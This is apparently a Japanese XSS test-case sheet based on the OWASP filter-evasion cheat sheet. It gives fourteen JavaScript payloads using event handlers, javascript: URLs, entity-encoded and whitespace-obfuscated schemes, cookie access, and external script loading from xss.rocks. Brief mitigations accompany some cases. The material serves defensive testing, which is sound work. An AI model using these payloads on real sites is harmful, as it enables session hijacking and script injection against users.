# XSS テストケース集

参考: https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html

## テストケース1: SVGを使用したXSS

```javascript
javascript:/*--></title></style></textarea></script></xmp>
<svg/onload='+/"`/+/onmouseover=1/+/[*/[]/+alert(42);//'>
```

対策: nonceの設定で防御可能

## テストケース2: リンクを使用したCookie窃取

```javascript
let link = document.createElement('a');
link.href = "javascript:void(0)";
link.onmouseover = function() {
  alert(document.cookie);
};
link.innerText = "xxs link";
document.body.appendChild(link);
```

対策: CookieをJavaScriptからアクセス不可に設定

## テストケース3: innerHTML経由のスクリプト注入

```javascript
var div = document.createElement('div');
div.innerHTML = '<IMG """><SCRIPT>alert("XSS")</SCRIPT>"\\>';
document.body.appendChild(div);
```

## テストケース4: 要素の属性を利用したXSS

```javascript
// リンクによるJavaScript実行
var link = document.createElement('a');
link.href = "javascript:alert(String.fromCharCode(88,83,83))";
link.innerText = "Click Me!";
document.body.appendChild(link);

// img要素のonmouseoverイベント
var img1 = document.createElement('img');
img1.src = '#';
img1.setAttribute('onmouseover', "alert('xxs')");
document.body.appendChild(img1);

// 空のsrc属性
var img2 = document.createElement('img');
img2.setAttribute('src', '');
img2.setAttribute('onmouseover', "alert('xxs')");
document.body.appendChild(img2);

// src属性なし
var img3 = document.createElement('img');
img3.setAttribute('onmouseover', "alert('xxs')");
document.body.appendChild(img3);
```

## テストケース5: onerrorイベントを利用したXSS

```javascript
// onerrorでのalert
var img1 = document.createElement('img');
img1.src = '/';
img1.setAttribute('onerror', "alert(String.fromCharCode(88,83,83))");
document.body.appendChild(img1);

// 文字コードを使用したalert
var img2 = document.createElement('img');
img2.setAttribute('src', 'x');
img2.setAttribute('onerror', "&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041");
document.body.appendChild(img2);
```

## テストケース6: URLエンコーディングを利用したXSS

```javascript
// 通常のJavaScript URL
var link1 = document.createElement('a');
link1.href = "javascript:alert('XSS')";
link1.innerText = "Click Me!";
document.body.appendChild(link1);

// 10進数エンコーディング
var link2 = document.createElement('a');
link2.href = "&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041";
link2.innerText = "Click Me";
document.body.appendChild(link2);

// 16進数エンコーディング
var link3 = document.createElement('a');
link3.href = "&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29";
link3.innerText = "Click Me";
document.body.appendChild(link3);

// スペース挿入
var link4 = document.createElement('a');
link4.href = "jav   ascript:alert('XSS');";
link4.innerText = "Click Me";
document.body.appendChild(link4);

// タブ文字挿入
var link5 = document.createElement('a');
link5.href = "jav\tascript:alert('XSS');";
link5.innerText = "Click Me";
document.body.appendChild(link5);

// 改行文字挿入
var link6 = document.createElement('a');
link6.href = "jav\nascript:alert('XSS');";
link6.innerText = "Click Me";
document.body.appendChild(link6);
```

## テストケース7: 外部スクリプト読み込み

```javascript
var script = document.createElement('script');
script.src = "http://xss.rocks/xss.js";
document.body.appendChild(script);
```

## テストケース8: onload属性を利用したXSS

```javascript
var body = document.createElement('body');
body.setAttribute('onload', 'alert("XSS")');
document.documentElement.appendChild(body);
```

## テストケース9: URLパラメータを利用したXSS

```javascript
var script = document.createElement('script');
script.src = '<[http://xss.rocks/xss.js?<](http://xss.rocks/xss.js?%3C)>' + ' B >';
document.body.appendChild(script);
```

## テストケース10: eval関数を利用したXSS

```javascript
eval("\";alert('XSS');//");
```

## テストケース11: コンストラクタを利用したXSS

```javascript
Set.constructor`alert\x28document.domain\x29`
```

## テストケース12: CSSを利用したXSS

```javascript
var img = document.createElement('img');
img.setAttribute('style', 'exp/*<A STYLE=\'no\xss:noxss("*//*");xss:ex/XSS//*/*/pression(alert("XSS"))\'>');
document.body.appendChild(img);
```

## テストケース13: 背景画像を利用したXSS

```javascript
var style1 = document.createElement('style');
style1.type = 'text/css';
style1.innerHTML = 'BODY { background: url("javascript:alert(\'XSS\')") }';
document.head.appendChild(style1);

var style2 = document.createElement('style');
style2.type = 'text/css';
style2.innerHTML = 'BODY { background: url("<javascript:alert(\'XSS\')>") }';
document.head.appendChild(style2);
```

## テストケース14: ASCIIエンコーディングを利用したXSS

```javascript
var script = document.createElement('script');
script.innerHTML = "¼script¾alert('XSS')¼/script¾";
document.body.appendChild(script);
```

## セキュリティ対策のまとめ

1. Content Security Policy (CSP)の適切な設定
2. 入力値の適切なサニタイズ処理
3. HttpOnlyフラグの使用
4. DOMPurifyなどのライブラリの使用
5. X-XSS-Protectionヘッダーの設定
6. エスケープ処理の徹底
7. バリデーションの実装
8. フレームワークの組み込みXSS対策機能の活用
